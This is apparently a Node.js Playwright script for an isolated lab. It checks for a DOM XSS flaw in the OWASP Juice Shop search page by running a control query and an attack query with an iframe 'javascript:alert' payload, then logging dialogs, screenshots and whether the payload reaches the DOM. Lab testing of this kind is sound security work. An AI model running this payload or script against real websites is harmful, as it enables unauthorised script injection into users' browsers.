// DOM XSS у пошуку Juice Shop (контроль + атака). Лише для ізольованого стенда labnet.
// Використання: node xss.mjs <каталог_результатів>
import { chromium } from 'playwright'
import { mkdirSync, writeFileSync } from 'node:fs'

const T = process.env.TARGET || 'http://target:3000'
const out = process.argv[2]
mkdirSync(out, { recursive: true })
const payload = '<iframe src="javascript:alert(`xss`)">'

async function run(name, query) {
  const browser = await chromium.launch({ args: ['--no-sandbox'] })
  const page = await browser.newPage()
  const dialogs = []
  const requests = []
  page.on('dialog', async (d) => { dialogs.push({ type: d.type(), message: d.message() }); await d.dismiss() })
  page.on('request', (r) => { if (r.url().includes('/rest/')) requests.push(`${r.method()} ${r.url()}`) })
  const url = `${T}/#/search?q=${encodeURIComponent(query)}`
  await page.goto(url, { waitUntil: 'networkidle' })
  await page.waitForTimeout(2500)
  await page.screenshot({ path: `${out}/${name}.png` })
  const html = await page.content()
  writeFileSync(`${out}/${name}.json`, JSON.stringify({ url, dialogs, restRequests: requests,
    payloadInDom: html.includes('<iframe src="javascript:alert(`xss`)">') }, null, 2))
  await browser.close()
  return dialogs.length
}

const c = await run('xss-control-apple', 'apple')
const a = await run('xss-attack-search', payload)
console.log(`xss-control-apple: диалогів alert = ${c}`)
console.log(`xss-attack-search: диалогів alert = ${a}`)
